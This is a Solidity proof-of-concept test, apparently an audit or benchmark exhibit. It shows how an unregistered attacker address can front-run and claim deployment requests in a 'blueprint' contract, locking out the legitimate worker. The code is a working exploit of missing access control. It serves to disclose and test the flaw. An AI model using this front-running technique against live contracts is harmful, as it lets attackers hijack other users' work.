// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L07_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant ATTACKER = address(0xA77AC4);

    function _createDeploymentRequest(bytes32 pid, string memory proposal) internal returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://app.crestal.network");
    }

    function _workerSubmitProbe(bytes32 pid, bytes32 req) internal returns (bool) {
        vm.prank(workerAddress);
        return _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate worker registers a public key (normal setup).
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        // Baseline: a fresh deployment request can be claimed by the legitimate worker.
        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _createDeploymentRequest(pid1, "proposal-1");
        bool okBefore = _workerSubmitProbe(pid1, req1);
        assertTrue(okBefore, "baseline worker claim failed");

        // Attack: an unregistered attacker claims a fresh request before the worker.
        bytes32 pid2 = keccak256("project-2");
        bytes32 req2 = _createDeploymentRequest(pid2, "proposal-2");
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER, "attacker did not become assigned worker");

        // Legitimate worker's fresh claim for the same kind of request now reverts.
        bool okAfter = _workerSubmitProbe(pid2, req2);
        assertFalse(okAfter, "legitimate worker was not blocked");
    }
}
